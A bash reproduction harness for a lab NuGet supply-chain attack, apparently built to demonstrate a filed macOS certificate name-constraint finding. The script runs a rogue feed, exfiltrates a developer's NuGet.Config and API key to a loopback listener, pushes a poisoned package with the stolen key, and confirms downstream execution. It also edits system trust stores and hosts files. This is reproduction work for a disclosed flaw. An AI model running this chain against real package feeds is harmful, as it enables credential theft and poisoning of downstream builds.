#!/usr/bin/env bash
# Downstream supply-chain chain (owned lab, inert material).
#
# 1. A victim build restores from a hijacked internal feed identity (svc-b.lab.test) whose
#    CN-only certificate was issued outside its CA's DNS NameConstraints. On macOS the stock
#    client accepts it (the filed finding); on Windows/Linux it denies.
# 2. The actor package that the victim restores runs a buildTransitive target which reads the
#    developer's NuGet.Config (synthetic HOME) and posts it to a loopback listener.
# 3. The actor uses the captured internal-feed API key to push Contoso.Shared 1.0.1 (a
#    package whose buildTransitive target executes) to the trusted internal feed
#    (svc-a.lab.test, a properly certified identity inside the CA's permitted subtree).
# 4. A downstream project restoring `Contoso.Shared 1.0.*` from the trusted feed picks the
#    poisoned 1.0.1 and executes it during a release publish.
#
# Controls: forged-SAN/wrong-name victim identity (implicitly, Windows/Linux), downstream
# before the push (benign 1.0.0), push with a wrong API key (401), push with no key (401).
set -uo pipefail

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
WORK="$ROOT/work"
OUT="$WORK/out"
rm -rf "$WORK"
mkdir -p "$OUT" "$WORK/build"
OSNAME="${RUNNER_OS:-$(uname -s)}"
case "$OSNAME" in
  macOS) PLAT=macos ;;
  Windows) PLAT=windows ;;
  Linux) PLAT=linux ;;
  *) PLAT=other ;;
esac
DOTNET="${DOTNET:-dotnet}"
PY=""
for c in python3 python; do command -v "$c" >/dev/null 2>&1 && { PY="$c"; break; }; done
[ -n "$PY" ] || { echo "FATAL: no python"; exit 1; }
M="$OUT/supply-$PLAT.txt"
SCHEME=https; INSECURE=""
if [ "${LAB_PLAIN:-0}" = "1" ]; then SCHEME=http; INSECURE=' allowInsecureConnections="true"'; fi
HOST_A=svc-a.lab.test; HOST_B=svc-b.lab.test
if [ "${LAB_LOCALHOST:-0}" = "1" ]; then HOST_A=127.0.0.1; HOST_B=127.0.0.1; fi
: > "$M"
note() { printf '%s\n' "$*" | tee -a "$M"; }
hr() { note "------------------------------------------------------------------------"; }
sha() {
  if command -v sha256sum >/dev/null 2>&1; then sha256sum "$1" | cut -d' ' -f1
  elif command -v shasum >/dev/null 2>&1; then shasum -a 256 "$1" | cut -d' ' -f1
  else echo unknown; fi
}
export NUGET_CERT_REVOCATION_MODE=offline DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1

note "== environment =="
note "utc=$(date -u +%Y-%m-%dT%H:%M:%SZ) platform=$PLAT runner_os=$OSNAME dotnet=$($DOTNET --version 2>&1)"
$DOTNET --list-runtimes 2>&1 | grep -E 'NETCore.App (10|11)' | sed 's/^ */  /' | tee -a "$M"
hr

note "== 1. harness + disposable PKI =="
{ "$DOTNET" build "$ROOT/NameCheck/NameCheck.csproj" -c Release -o "$WORK/build" -v minimal --nologo; } >>"$M" 2>&1
[ -f "$WORK/build/NameCheck.dll" ] || { note "FATAL: harness build failed"; exit 1; }
"$DOTNET" "$WORK/build/NameCheck.dll" gen "$WORK/pki" 2>&1 | tee -a "$M"
P="$WORK/pki"
hr

note "== 2. install lab root and route both feed identities =="
TRUST=failed
case "$PLAT" in
  macos)
    if sudo -n security add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain "$P/root.cer" >>"$M" 2>&1; then TRUST=installed
    elif sudo security add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain "$P/root.cer" >>"$M" 2>&1; then TRUST=installed; fi ;;
  linux)
    if sudo cp "$P/root.pem" /usr/local/share/ca-certificates/lab-interop-root.crt >>"$M" 2>&1 \
       && sudo update-ca-certificates >>"$M" 2>&1; then TRUST=installed; fi ;;
  windows)
    CERT="$P/root.cer"
    command -v cygpath >/dev/null 2>&1 && CERT="$(cygpath -w "$P/root.cer")"
    if certutil -addstore -f Root "$CERT" >>"$M" 2>&1; then TRUST=installed
    elif certutil -user -addstore -f Root "$CERT" >>"$M" 2>&1; then TRUST=installed; fi ;;
esac
HOSTS=/etc/hosts
[ "$PLAT" = windows ] && HOSTS="/c/Windows/System32/drivers/etc/hosts"
HOSTS_OK=no
if [ "$PLAT" = windows ]; then
  printf '\r\n127.0.0.1 svc-b.lab.test\r\n127.0.0.1 svc-a.lab.test\r\n' >> "$HOSTS" 2>>"$M" && HOSTS_OK=yes
else
  { echo "127.0.0.1 svc-b.lab.test"; echo "127.0.0.1 svc-a.lab.test"; } | sudo tee -a "$HOSTS" >>"$M" 2>&1 && HOSTS_OK=yes
fi
note "trust_install=$TRUST hosts_route=$HOSTS_OK"
hr

note "== 3. feeds and listener =="
ROGUE_PORT=4443
INTERNAL_PORT=4445
EXFIL_PORT=8081
API_KEY="LAB-INTERNAL-FEED-KEY-0001"
ROGUE_DIR="$WORK/rogue"
INTERNAL_DIR="$WORK/internal"
mkdir -p "$ROGUE_DIR" "$INTERNAL_DIR"
cp "$ROOT/supply/rogue/Contoso.Build.Helper.1.0.0.nupkg" "$ROGUE_DIR/"
cp "$ROOT/supply/internal/Contoso.Shared.1.0.0.nupkg" "$INTERNAL_DIR/"
ROGUE_LOG="$WORK/rogue.jsonl"; INTERNAL_LOG="$WORK/internal.jsonl"
: > "$ROGUE_LOG"; : > "$INTERNAL_LOG"
{ cat "$P/leaves/cn-outside.pem"; echo; cat "$P/ca.pem"; } > "$WORK/rogue-chain.pem"
{ cat "$P/leaves/san-inside.pem"; echo; cat "$P/ca.pem"; } > "$WORK/internal-chain.pem"

"$PY" "$ROOT/actor/scripts/exfil_listener.py" --port "$EXFIL_PORT" --out "$WORK/exfil.json" >"$OUT/exfil-listener.log" 2>&1 &
LISTENER=$!
PLAIN_ARG=""; [ "$SCHEME" = http ] && PLAIN_ARG="--plain"
"$PY" "$ROOT/actor/scripts/feed_chain.py" --port "$ROGUE_PORT" $PLAIN_ARG \
  --cert "$WORK/rogue-chain.pem" --key "$P/leaves/cn-outside.key" \
  --log "$ROGUE_LOG" --packages "$ROGUE_DIR" --mode rogue --basic-auth >"$OUT/rogue-feed.log" 2>&1 &
ROGUE=$!
"$PY" "$ROOT/actor/scripts/feed_chain.py" --port "$INTERNAL_PORT" $PLAIN_ARG \
  --cert "$WORK/internal-chain.pem" --key "$P/leaves/san-inside.key" \
  --log "$INTERNAL_LOG" --packages "$INTERNAL_DIR" --mode internal --api-key "$API_KEY" >"$OUT/internal-feed.log" 2>&1 &
INTERNAL=$!
trap 'kill $LISTENER $ROGUE $INTERNAL 2>/dev/null' EXIT
sleep 2
note "rogue_probe=$(curl -k -s -o /dev/null -w '%{http_code}' --max-time 10 "$SCHEME://$HOST_B:$ROGUE_PORT/v3/index.json")"
note "internal_probe=$(curl -k -s -o /dev/null -w '%{http_code}' --max-time 10 "$SCHEME://$HOST_A:$INTERNAL_PORT/v3/index.json")"
hr

note "== 4. victim build restores from the hijacked identity =="
V="$WORK/victim"
HOME_DIR="$WORK/home"
mkdir -p "$V" "$HOME_DIR/.nuget/NuGet"
cp "$ROOT/actor/Victim/Victim.csproj" "$ROOT/actor/Victim/Program.cs" "$V/"
cat > "$HOME_DIR/.nuget/NuGet/NuGet.Config" <<CFG
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <packageSources>
    <add key="internal" value="$SCHEME://$HOST_A:$INTERNAL_PORT/v3/index.json"$INSECURE />
  </packageSources>
  <apikeys>
    <add key="internal" value="$API_KEY" />
  </apikeys>
</configuration>
CFG
cat > "$V/NuGet.config" <<CFG
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <packageSources>
    <clear />
    <add key="lab-feed" value="$SCHEME://$HOST_B:$ROGUE_PORT/v3/index.json"$INSECURE />
  </packageSources>
  <packageSourceCredentials>
    <lab-feed>
      <add key="Username" value="lab-victim" />
      <add key="ClearTextPassword" value="lab-secret-031" />
      <add key="ValidAuthenticationTypes" value="basic" />
    </lab-feed>
  </packageSourceCredentials>
  <config>
    <add key="globalPackagesFolder" value="$WORK/victim-pkgs" />
    <add key="signatureValidationMode" value="accept" />
  </config>
</configuration>
CFG
CANARY="$V/canary-0600.txt"
printf '%s\n' 'LAB-ONLY owner-only file: LAB-SUPPLY-CHAIN-CANARY-0011' > "$CANARY"
chmod 600 "$CANARY" 2>/dev/null || true
export NUGET_PACKAGES="$WORK/victim-pkgs" NUGET_HTTP_CACHE_PATH="$WORK/victim-cache"
export HOME="$HOME_DIR"
set +e
RESTORE_OUT="$("$DOTNET" restore "$V/Victim.csproj" --configfile "$V/NuGet.config" -v normal --nologo 2>&1)"
RESTORE_RC=$?
set +e
printf '%s\n' "$RESTORE_OUT" >>"$M"
note "victim_restore_exit=$RESTORE_RC"
grep -E 'error NU|Installed Contoso' "$M" | tail -3
if [ "$RESTORE_RC" = 0 ]; then
  set +e
  PUB_OUT="$("$DOTNET" publish "$V/Victim.csproj" -c Release -o "$V/out" --no-restore \
    -p:LabCanary="$CANARY" -p:LabSyntheticDir="$HOME_DIR" \
    -p:LabExfilUrl="http://127.0.0.1:$EXFIL_PORT/exfil" -v minimal --nologo 2>&1)"
  PUB_RC=$?
  set +e
  printf '%s\n' "$PUB_OUT" >>"$M"
  note "victim_publish_exit=$PUB_RC"
else
  note "victim_publish_exit=not_reached"
fi
sleep 1
EXFIL=no; KEY_CAPTURED=no; KEY_MATCH=no
if [ -f "$WORK/exfil.json" ]; then
  EXFIL=yes
  EA="$WORK/exfil.json"
  [ "$PLAT" = windows ] && command -v cygpath >/dev/null 2>&1 && EA="$(cygpath -w "$EA")"
  KEY_CAPTURED_KEY="$("$PY" - "$EA" <<'PY'
import json, re, sys
d = json.load(open(sys.argv[1]))
for f in d.get("synthetic_files", []):
    if f.get("path", "").endswith("NuGet/NuGet.Config") or f.get("path", "").endswith("NuGet.Config"):
        content = f.get("content", "")
        m = re.search(r'<apikeys>.*?<add key="[^"]+" value="([^"]+)"', content, re.S)
        if m:
            print(m.group(1)); raise SystemExit
print("")
PY
)"
  if [ -n "$KEY_CAPTURED_KEY" ]; then KEY_CAPTURED=yes; fi
  [ "$KEY_CAPTURED_KEY" = "$API_KEY" ] && KEY_MATCH=yes
  note "exfil_received=yes key_captured=$KEY_CAPTURED key_matches_configured=$KEY_MATCH (key value not logged)"
else
  note "exfil_received=no key_captured=no"
fi
hr

note "== 5. downstream baseline (before the actor push) =="
DS="$WORK/downstream"
mkdir -p "$DS"
cp "$ROOT/supply/Downstream/Downstream.csproj" "$ROOT/supply/Downstream/Program.cs" "$DS/"
cat > "$DS/NuGet.config" <<CFG
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <packageSources>
    <clear />
    <add key="internal" value="$SCHEME://$HOST_A:$INTERNAL_PORT/v3/index.json"$INSECURE />
  </packageSources>
  <config>
    <add key="globalPackagesFolder" value="$WORK/ds-pkgs-before" />
    <add key="signatureValidationMode" value="accept" />
  </config>
</configuration>
CFG
DS_PUBLISH() { # <tag>
  local tag="$1"
  rm -rf "$WORK/ds-pkgs-$tag" "$WORK/ds-cache-$tag"
  NUGET_PACKAGES="$WORK/ds-pkgs-$tag" NUGET_HTTP_CACHE_PATH="$WORK/ds-cache-$tag" \
    "$DOTNET" restore "$DS/Downstream.csproj" --configfile "$DS/NuGet.config" -v minimal --nologo 2>&1 | tee -a "$M"
  local rc=${PIPESTATUS[0]}
  if [ "$rc" = 0 ]; then
    NUGET_PACKAGES="$WORK/ds-pkgs-$tag" NUGET_HTTP_CACHE_PATH="$WORK/ds-cache-$tag" \
      "$DOTNET" publish "$DS/Downstream.csproj" -c Release -o "$DS/out-$tag" --no-restore \
      -p:LabCanary="$CANARY" -v minimal --nologo 2>&1 | tee -a "$M"
  fi
  local ver; ver=$(grep -o 'Contoso.Shared/[0-9.]*' "$DS/obj/project.assets.json" 2>/dev/null | head -1)
  note "downstream_$tag version=$ver restore_exit=$rc marker=$([ -f "$DS/downstream-poisoned.txt" ] && echo yes || echo no)"
}
rm -f "$DS/downstream-poisoned.txt"
DS_PUBLISH before
BEFORE_MARKER=$([ -f "$DS/downstream-poisoned.txt" ] && echo yes || echo no)
BEFORE_VER=$(grep -o 'Contoso.Shared/[0-9.]*' "$DS/obj/project.assets.json" 2>/dev/null | head -1)
rm -f "$DS/downstream-poisoned.txt"
hr

note "== 6. actor push attempts to the trusted internal feed =="
MALICIOUS="$ROOT/supply/malicious/Contoso.Shared.1.0.1.nupkg"
PUSH_WRONG_STATUS=not_attempted
PUSH_OK_STATUS=not_attempted
if [ "$KEY_CAPTURED" = yes ] && [ "$KEY_MATCH" = yes ]; then
  set +e
  WRONG_OUT="$("$DOTNET" nuget push "$MALICIOUS" --source "$SCHEME://$HOST_A:$INTERNAL_PORT/v3/index.json" \
    --api-key "LAB-WRONG-KEY" --configfile "$DS/NuGet.config" 2>&1)"
  WRONG_RC=$?
  set +e
  printf '%s\n' "$WRONG_OUT" >>"$M"
  PUSH_WRONG_STATUS=$(grep -oiE 'unauthorized|40[0-9]|50[0-9]' <<<"$WRONG_OUT" | head -1)
  [ -z "$PUSH_WRONG_STATUS" ] && PUSH_WRONG_STATUS="rc=$WRONG_RC"
  note "push_wrong_key=$PUSH_WRONG_STATUS"

  set +e
  PUSH_OUT="$("$DOTNET" nuget push "$MALICIOUS" --source "$SCHEME://$HOST_A:$INTERNAL_PORT/v3/index.json" \
    --api-key "$KEY_CAPTURED_KEY" --configfile "$DS/NuGet.config" 2>&1)"
  PUSH_RC=$?
  set +e
  printf '%s\n' "$PUSH_OUT" >>"$M"
  if [ "$PUSH_RC" = 0 ]; then
    PUSH_OK_STATUS=201
  else
    PUSH_OK_STATUS=$(grep -oiE 'unauthorized|40[0-9]|50[0-9]' <<<"$PUSH_OUT" | head -1)
    [ -z "$PUSH_OK_STATUS" ] && PUSH_OK_STATUS="rc=$PUSH_RC"
  fi
  note "push_stolen_key=$PUSH_OK_STATUS"
else
  note "push_skipped: no captured key (victim hop did not complete on this platform)"
fi
STOLEN_PRESENT=no
[ -f "$INTERNAL_DIR/contoso.shared.1.0.1.nupkg" ] && STOLEN_PRESENT=yes
STOLEN_SHA=""
[ "$STOLEN_PRESENT" = yes ] && STOLEN_SHA="$(sha "$INTERNAL_DIR/contoso.shared.1.0.1.nupkg")"
note "feed_has_poisoned_version=$STOLEN_PRESENT sha256=$STOLEN_SHA"
hr

note "== 7. downstream after the push (trusted feed, floating 1.0.*) =="
if [ "$STOLEN_PRESENT" = yes ]; then
  DS_PUBLISH after
else
  note "downstream_after skipped: poisoned version not on the trusted feed"
fi
AFTER_MARKER=$([ -f "$DS/downstream-poisoned.txt" ] && echo yes || echo no)
AFTER_VER=$(grep -o 'Contoso.Shared/[0-9.]*' "$DS/obj/project.assets.json" 2>/dev/null | head -1)
LEAK="$DS/out-after/downstream-leak.txt"
LEAK_PRESENT=no; LEAK_SHA=""
[ -f "$LEAK" ] && { LEAK_PRESENT=yes; LEAK_SHA="$(sha "$LEAK")"; }
note "downstream_after marker=$AFTER_MARKER leak=$LEAK_PRESENT leak_sha256=$LEAK_SHA canary_sha256=$(sha "$CANARY")"
[ -f "$DS/downstream-poisoned.txt" ] && sed 's/^/  poison: /' "$DS/downstream-poisoned.txt" | tee -a "$M"
hr

note "== 8. summary =="
SUMMARY="$OUT/summary-supply-$PLAT.json"
CANARY_SHA="$(sha "$CANARY")"
NOW="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
cat > "$SUMMARY" <<JSONEOF
{
  "leg": "supply-chain",
  "platform": "$PLAT",
  "runner_os": "$OSNAME",
  "utc": "$NOW",
  "sdk_version": "$($DOTNET --version 2>&1 | tail -1)",
  "trust_install": "$TRUST",
  "hosts_route": "$HOSTS_OK",
  "victim_restore_exit": $RESTORE_RC,
  "victim_publish_exit": ${PUB_RC:-99},
  "exfil_received": "$EXFIL",
  "api_key_captured": "$KEY_CAPTURED",
  "api_key_matches_configured": "$KEY_MATCH",
  "push_wrong_key_status": "$PUSH_WRONG_STATUS",
  "push_stolen_key_status": "$PUSH_OK_STATUS",
  "feed_has_poisoned_version": "$STOLEN_PRESENT",
  "poisoned_sha256": "$STOLEN_SHA",
  "downstream_before_version": "$BEFORE_VER",
  "downstream_before_marker": "$BEFORE_MARKER",
  "downstream_after_version": "$AFTER_VER",
  "downstream_after_marker": "$AFTER_MARKER",
  "downstream_leak": "$LEAK_PRESENT",
  "downstream_leak_sha256": "$LEAK_SHA",
  "canary_sha256": "$CANARY_SHA"
}
JSONEOF
cat "$SUMMARY" | tr -d '\n' | tee -a "$M" > /dev/null
echo >> "$M"
cp "$ROGUE_LOG" "$OUT/rogue-feed-$PLAT.jsonl" 2>/dev/null || true
cp "$INTERNAL_LOG" "$OUT/internal-feed-$PLAT.jsonl" 2>/dev/null || true
note "LEG_SUMMARY supply $PLAT $(cat "$SUMMARY" 2>/dev/null | tr -d '\n' | cut -c1-500)"
note "== END =="
